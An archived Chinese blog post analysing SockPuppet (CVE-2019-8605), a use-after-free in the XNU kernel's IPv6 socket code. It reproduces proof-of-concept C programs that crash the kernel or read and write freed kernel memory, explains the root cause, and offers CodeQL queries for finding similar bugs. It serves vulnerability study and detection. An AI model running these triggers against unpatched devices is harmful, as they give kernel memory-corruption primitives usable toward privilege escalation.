---
title: 'SockPuppet学习记录(一) : 漏洞分析'
author: muhe
blog_name: o0xmuhe's blog
blog_url: https://o0xmuhe.github.io/
source_url: https://o0xmuhe.github.io/2021/02/28/SockPuppet%E5%AD%A6%E4%B9%A0%E8%AE%B0%E5%BD%95-%E4%B8%80-%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90
published_at: '2021-02-27'
archived_at: '2027-01-02'
category: 04-vuln-research
tags:
- 漏洞分析
- macOS
- XNU
- CodeQL
- iOS
summary: Basic 这个漏洞是由pj0的 nedwill 发现的，而且是一个品相极佳的可以用于越狱的漏洞，本文只是对漏洞进行分析，并且思考/尝试使用CodeQL对该类型漏洞覆盖。当然，在看了原作者的文章之后，才发现nedwill是利用Fuzzing的手段发现的这个漏洞，并且在挖掘读/写原语的时候也是借助了Fuzzing的手段，...
license: 版权归原作者所有
content_hash: sha256:ebd88fddcae2a0b7fae4f3ebfe382886d434cd76292e8cfe81398fdc67832913
---

> **原文标题**：SockPuppet学习记录(一) : 漏洞分析
> **作者 / 博客**：muhe（[o0xmuhe's blog](https://o0xmuhe.github.io/)）
> **原文链接**：<https://o0xmuhe.github.io/2021/02/28/SockPuppet%E5%AD%A6%E4%B9%A0%E8%AE%B0%E5%BD%95-%E4%B8%80-%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90>
> **发布日期**：2021-02-27 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Basic

这个漏洞是由pj0的 `nedwill` 发现的，而且是一个品相极佳的可以用于越狱的漏洞，本文只是对漏洞进行分析，并且思考/尝试使用CodeQL对该类型漏洞覆盖。当然，在看了原作者的[文章](https://googleprojectzero.blogspot.com/2019/12/sockpuppet-walkthrough-of-kernel.html)之后，才发现nedwill是利用Fuzzing的手段发现的这个漏洞，并且在挖掘读/写原语的时候也是借助了Fuzzing的手段，可以说十分的巧妙和高效了。

- 漏洞issue ：[1806 - project-zero - Project Zero - Monorail](https://bugs.chromium.org/p/project-zero/issues/detail?id=1806&sort=-id&colspec=ID%20Type%20Status%20Priority%20Milestone%20Owner%20Summary&q=owner:nedwill@google.com&can=1)
- 系统版本：10.14.3
- xnu代码：

![Issue%201806%20XNU%20Use-after-free%20due%20to%20stale%20pointer%20a2555a06c23846e09d40b51e696047aa/Untitled.png](https://my-own-image.oss-cn-beijing.aliyuncs.com/img/sockpuppet1/xnu.png)

# poc

## raw poc

在测试原始PoC获得的Crash信息如下：

![Issue%201806%20XNU%20Use-after-free%20due%20to%20stale%20pointer%20a2555a06c23846e09d40b51e696047aa/Untitled%201.png](https://my-own-image.oss-cn-beijing.aliyuncs.com/img/sockpuppet1/crash.png)

原始PoC使用了`raw socket`触发，但是美中不足，这个方式必须要root权限才能触发。
(定制化`sockaddr_in6` 需要`raw socket`)

```c
#define IPPROTO_IP 0

#define IN6_ADDR_ANY { 0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0 }
#define IN6_ADDR_LOOPBACK { 0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,1 }

int main() {
    int s = socket(AF_INET6, SOCK_RAW, IPPROTO_IP);
    printf("res0: %d\n", s);
    struct sockaddr_in6 sa1 = {
        .sin6_len = sizeof(struct sockaddr_in6),
        .sin6_family = AF_INET6,
        .sin6_port = 65000,
        .sin6_flowinfo = 3,
        .sin6_addr = IN6_ADDR_LOOPBACK,
        .sin6_scope_id = 0,
    };
    struct sockaddr_in6 sa2 = {
        .sin6_len = sizeof(struct sockaddr_in6),
        .sin6_family = AF_INET6,
        .sin6_port = 65001,
        .sin6_flowinfo = 3,
        .sin6_addr = IN6_ADDR_ANY,
        .sin6_scope_id = 0,
    };

    int res = connect(s, (const sockaddr*)&sa1, sizeof(sa1));
    printf("res1: %d\n", res);

    unsigned char buffer[4] = {};
    res = setsockopt(s, 41, 50, buffer, sizeof(buffer));
    printf("res1.5: %d\n", res);

    res = connect(s, (const sockaddr*)&sa2, sizeof(sa2));
    printf("res2: %d\n", res);

    close(s);
    printf("done\n");
}
```

## read

后续ned经过研究发现可以通过tcp socket方式触发，可以用于read free’d memroy:

```c
#include <stdio.h>
#include <unistd.h>
#include <netinet/in.h>

/*
TCP-based reproducer for CVE-2019-8605
This has the benefit of being reachable from the app sandbox on iOS 12.2.
*/

#define IPV6_3542PKTINFO 46

int main() {
    int s = socket(AF_INET6, SOCK_STREAM, IPPROTO_TCP);
    printf("res0: %d\n", s);

    unsigned char buffer[1] = {'\xaa'};
    int res = setsockopt(s, IPPROTO_IPV6, IPV6_3542PKTINFO, buffer, sizeof(buffer));
    printf("res1: %d\n", res);

    res = disconnectx(s, 0, 0);
    printf("res2: %d\n", res);

    socklen_t buffer_len = sizeof(buffer);

    //get sth from ...
    res = getsockopt(s, IPPROTO_IPV6, IPV6_3542PKTINFO, buffer, &buffer_len);
    printf("res3: %d\n", res);
    printf("got %d\n", buffer[0]);

    close(s);
    printf("done\n");
}
```

## write

经过nedwill的Fuzzing测试，发现了write free’d memory 的PoC：

```c
//
//  setoptshut.m
//  ExploitDev
//  TCP-based reproducer for CVE-2019-8605, using SONPX_SETOPTSHUT to do a
//  write to the freed memory. Tested on iOS 12.2.
//
//  Created by Ned Williamson on 6/17/19.
//  Copyright © 2019 Ned Williamson. All rights reserved.
//

#import <UIKit/UIKit.h>
#import "AppDelegate.h"

#include <stdio.h>
#include <unistd.h>
#include <netinet/in.h>

#define IPV6_USE_MIN_MTU 42

int main(int argc, char * argv[]) {
    while (1) {
    int s = socket(AF_INET6, SOCK_STREAM, IPPROTO_TCP);
    printf("res0: %d\n", s);

    // Permit setsockopt after disconnecting (and freeing socket options)
    struct so_np_extensions sonpx = {.npx_flags = SONPX_SETOPTSHUT, .npx_mask = SONPX_SETOPTSHUT};
    int res = setsockopt(s, SOL_SOCKET, SO_NP_EXTENSIONS, &sonpx, sizeof(sonpx));
    printf("res1: %d\n", res);

    int minmtu = -1;
    res = setsockopt(s, IPPROTO_IPV6, IPV6_USE_MIN_MTU, &minmtu, sizeof(minmtu));
    printf("res2: %d\n", res);

    res = disconnectx(s, 0, 0);
    printf("res3: %d\n", res);

    // set, write sth...
    res = setsockopt(s, IPPROTO_IPV6, IPV6_USE_MIN_MTU, &minmtu, sizeof(minmtu));
    printf("res4: %d\n", res);

    close(s);
    printf("done\n");
    }

    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil, NSStringFromClass([AppDelegate class]));
    }
}
```

# bug analysis

根据漏洞描述，可以看到漏洞的 root cause如下：

```c
void
in6_pcbdetach(struct inpcb *inp)
{
    // ...
    if (!(so->so_flags & SOF_PCBCLEARING)) {
        struct ip_moptions *imo;
        struct ip6_moptions *im6o;

        inp->inp_vflag = 0;
        if (inp->in6p_options != NULL) {
            m_freem(inp->in6p_options);
            inp->in6p_options = NULL; // <- good
        }
        ip6_freepcbopts(inp->in6p_outputopts); // <- bad
        ROUTE_RELEASE(&inp->in6p_route);
        // free IPv4 related resources in case of mapped addr
        if (inp->inp_options != NULL) {
            (void) m_free(inp->inp_options); // <- good
            inp->inp_options = NULL;
        }
```

漏洞路径 `bsd/netinet6/in6_pcb.c` ，协议族 `AF_INET6` 的处理函数，从函数名字来看是
断开连接时候会执行的一些操作（释放一些资源），但是释放之后忘记把指针置NULL，导致同一个套接字重连的时候又使用到了这个指针（悬垂指针）。
根据`nedwill`的描述，连接断开再`set/get socketopt`的场景可以触发。

![Issue%201806%20XNU%20Use-after-free%20due%20to%20stale%20pointer%20a2555a06c23846e09d40b51e696047aa/Untitled%202.png](https://my-own-image.oss-cn-beijing.aliyuncs.com/img/sockpuppet1/vuln_code.png)

进入函数之前有一个 socket `so_flags` 的检查，poc中的 `setsockopt()` 调用应该是为了能过进入漏洞逻辑设计的。

利用 `socket(AF_INET6, SOCK_STREAM, IPPROTO_TCP);` 这个poc，逻辑应该是：

- 创建socket连接
- setsockopt，为了后续可以进入漏洞代码分支，同时设置要读的数据
- disconnectx 断开连接，触发 free 逻辑
- getsockopt，读取已经释放的内存

写的逻辑类似，不过作者是找到了另外特殊的成员来完成写操作： `SONPX_SETOPTSHUT`

这个洞的品相太好了 :-)

# how to find by QL

## xnu database

可以从semmle官方网站下载

[Analyzing large open source projects](https://semmle.com/large-oss-projects)

## about this bug

看起来是：

```c
int demo(p){

  ptr, p2; // ....

    free(ptr);
    ptr = NULL;

    m_free(p->p1); // vuln!

  if(xxx){
        freem(p2);
        p2 = NULL;
  }

}
```

释放了内存之后，没有对指针做置NULL处理。

- 需要在同一个函数里，同一个代码块里。 **~~锁的问题考虑吗？~~**
- 释放逻辑，正则匹配下， xxxfree, freexxx, releasexxx之类的

## query 1

根据上面的描述，我们找到free 调用，且free调用下一行是特定的赋值表达式的情况：

```c
import cpp

from FunctionCall call, AssignExpr e
where call.getTarget().getName().regexpMatch(".*free.*?") and
    call.getEnclosingBlock() = e.getEnclosingBlock() and
    e.getRValue().(Literal).getValue() = "0" and
    call.getLocation().getStartLine() + 1 =  e.getLocation().getStartLine()
select call, call.getEnclosingFunction().getName(), call.getArgument(0)
```

![Issue%201806%20XNU%20Use-after-free%20due%20to%20stale%20pointer%20a2555a06c23846e09d40b51e696047aa/Untitled%203.png](https://my-own-image.oss-cn-beijing.aliyuncs.com/img/sockpuppet1/query1.png)

这里有一个问题，我尝试过 `free调用的参数作为赋值表达式的左值` 这条约束，但是加上之后就找不到任何结果了，如果有人知道原因还请指点一下 : )

## query 2

上面query可以找到 free后是set NULL的代码段，如果想找不满足条件的，可以检测free逻辑下一行是不是 instance of AssignExpr，当然这样比较粗糙，会存在误报。

```c
from FunctionCall call, Expr e
where call.getTarget().getName().regexpMatch(".*free.*?") and
    call.getEnclosingBlock() = e.getEnclosingBlock() and
    not(e instanceof AssignExpr ) and
    call.getLocation().getStartLine() + 1 =  e.getLocation().getStartLine()
select call, call.getEnclosingFunction().getName(), call.getArgument(0)
```

这样写，虽然可以找到目标代码，但是存在误报（优化TODO）：

![Issue%201806%20XNU%20Use-after-free%20due%20to%20stale%20pointer%20a2555a06c23846e09d40b51e696047aa/Untitled%204.png](https://my-own-image.oss-cn-beijing.aliyuncs.com/img/sockpuppet1/query2.png)
